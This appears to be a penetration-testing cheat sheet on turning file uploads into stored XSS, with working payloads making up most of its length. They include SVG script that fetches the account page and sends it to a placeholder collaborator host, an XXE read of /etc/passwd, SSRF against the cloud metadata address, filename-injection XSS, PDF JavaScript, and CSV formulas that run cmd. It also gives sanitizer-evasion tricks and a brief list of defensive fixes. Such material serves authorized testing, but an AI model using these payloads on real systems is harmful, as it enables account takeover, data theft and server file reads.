# Stored XSS & Client-Side via Upload

When the upload dir doesn't execute server-side code, the file can still be lethal the
moment the app **serves it to a browser**. The whole game is: *is the file served
same-origin, inline, with a content-type the browser will render as active content?* If
yes, you have stored XSS (or XXE/SSRF via the same XML formats). Use
`alert(document.domain)` to prove origin; escalate per `08`.

Legend: `‹…›` placeholder · `▸` technique · `⚑` quirk · `★` high-signal.

---

## The three conditions for upload XSS

1. **Same origin** — the file is served from the app's origin (not a separate sandbox
   domain / `usercontent` cookieless host). If it's on `*.usercontent.example`, XSS there
   doesn't touch the app's session — note the sandboxing as the control.
2. **Inline, not attachment** — `Content-Disposition: inline` (or absent), not
   `attachment`. `attachment` forces download = no render.
3. **Renderable content-type** — `image/svg+xml`, `text/html`, `application/xhtml+xml`,
   `text/xml`, or anything the browser will **sniff** as HTML (missing
   `X-Content-Type-Options: nosniff`).

Check all three on the stored file's response headers before crafting.

---

## SVG — the primary upload-XSS vector

SVG is XML that browsers execute as active content when served `image/svg+xml` inline.
It usually passes "image" allowlists and is **not raster-re-encoded** by most thumbnail
pipelines.

**▸ onload handler ★**
```xml
<svg xmlns="http://www.w3.org/2000/svg" onload="alert(document.domain)"/>
```
**▸ embedded script**
```xml
<svg xmlns="http://www.w3.org/2000/svg" width="1" height="1">
  <script>fetch('/account').then(r=>r.text()).then(t=>new Image().src='//‹COLLAB›/?'+btoa(t))</script>
</svg>
```
**▸ animate/set handlers (filter-dodging)**
```xml
<svg xmlns="http://www.w3.org/2000/svg"><a><animate attributeName=href values=javascript:alert(1) /></a></svg>
```
**▸ foreignObject HTML**
```xml
<svg xmlns="http://www.w3.org/2000/svg"><foreignObject><iframe src="javascript:alert(document.domain)"/></foreignObject></svg>
```
⚑ Some apps sanitize SVG (strip `<script>`/`on*`) — try handler-only, `<animate>`, CDATA
tricks, namespace confusion; if a sanitizer runs, fingerprint it (see the `xss` skill's
mXSS/DOMPurify reference). ⚑ Even when rendered via `<img src=x.svg>` (which *doesn't*
run SVG script), navigating directly to the SVG URL does — report the direct-URL vector.

### SVG is also XXE and SSRF (same file, different impact)
**▸ XXE file read (`07` G-section)**
```xml
<?xml version="1.0"?><!DOCTYPE svg [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<svg xmlns="http://www.w3.org/2000/svg"><text x="10" y="20">&xxe;</text></svg>
```
Works when the SVG is parsed server-side (rasterized to PNG/PDF) with a DTD-enabling
parser — the entity's content lands in the rendered output or an error.
**▸ SSRF via external image**
```xml
<svg xmlns:xlink="http://www.w3.org/1999/xlink" xmlns="http://www.w3.org/2000/svg">
  <image xlink:href="http://169.254.169.254/latest/meta-data/" height="10" width="10"/>
</svg>
```

---

## HTML / XHTML / XML upload

Any uploaded document the app serves same-origin as HTML runs immediately — no
sanitizer gap needed, it's raw HTML.
```html
<!-- shell.html / shell.xhtml / shell.xht -->
<script>alert(document.domain)</script>
```
Try extensions a blocklist forgets: `.html .htm .xhtml .xht .shtml .svg .xml .mhtml .vtt`.
⚑ `.xml` served `text/xml` can run script via XSLT/`<html>` namespace in some browsers.

---

## Filename-reflected XSS

The stored **filename** is echoed unencoded into a gallery, upload-success message, admin
file list, or `Content-Disposition`.
```
"><img src=x onerror=alert(document.domain)>.png
"><svg onload=alert(document.domain)>.jpg
```
⚑ High-value when the listing is an **admin** page — blind stored XSS firing in staff
context (plant a callback payload, `08`).

---

## PDF with JavaScript

Uploaded PDFs opened in a viewer may run embedded JS or trigger form/URI actions.
```
/OpenAction << /S /JavaScript /JS (app.alert(app.doc.documentFileName);) >>
```
Impact depends heavily on the viewer (Acrobat vs pdf.js vs browser built-in) and whether
it's rendered in the app origin. Also server-side PDF *generators* (wkhtmltopdf,
headless Chrome, PhantomJS) that render user HTML → SSRF/file read (`07`).

---

## Content-type sniffing XSS

No `X-Content-Type-Options: nosniff` and a response the browser can sniff as HTML (an
"image"/`text/plain`/`application/octet-stream` upload whose body starts with markup, or
an error page echoing your bytes):
```
<html><script>alert(document.domain)</script>   (as the file body; browser sniffs → HTML)
```
Legacy IE content-sniffing was the worst; modern browsers sniff less, but misconfigured
`text/plain` + markup still bites. Report the missing `nosniff`.

---

## Inline-vs-attachment (the control you're testing)

- `Content-Disposition: attachment` → browser downloads, no execution → **not XSS**
  (still note dangerous-type storage).
- `Content-Disposition: inline` / absent → renders → XSS if the type is active.
The fix you recommend: force `attachment`, serve user files from a **separate sandboxed
origin**, set `nosniff`, and restrict content-types.

---

## CSV / spreadsheet formula injection

Uploaded CSV later opened in Excel/Sheets executes formulas (DDE / command). Impact is
*client-side on whoever opens the export*, often an admin.
```
=cmd|'/C calc'!A1          @SUM(1+1)*cmd|'/C calc'!A1
=HYPERLINK("http://‹COLLAB›/?"&A1,"click")          +1+1      -1+1
```
⚑ Prefix a formula cell with `=`, `+`, `-`, `@`, or tab/CR to trigger. Report as "formula
injection in exported/stored CSV"; demo on your own export.

---

## Picking the vector

- Served inline + `image/svg+xml` → **SVG onload** (E1). Also test XXE/SSRF with the same
  upload (`07`).
- HTML/XHTML extension accepted + inline → raw HTML XSS.
- Filename shown in a UI → filename XSS (watch for admin/blind).
- Separate sandbox origin → XSS doesn't reach the session; pivot to XXE/SSRF/parser or
  report the lower-severity cross-origin issue.
- Everything downloads as `attachment` + `nosniff` → no client XSS; go server-side (`04`/`07`).
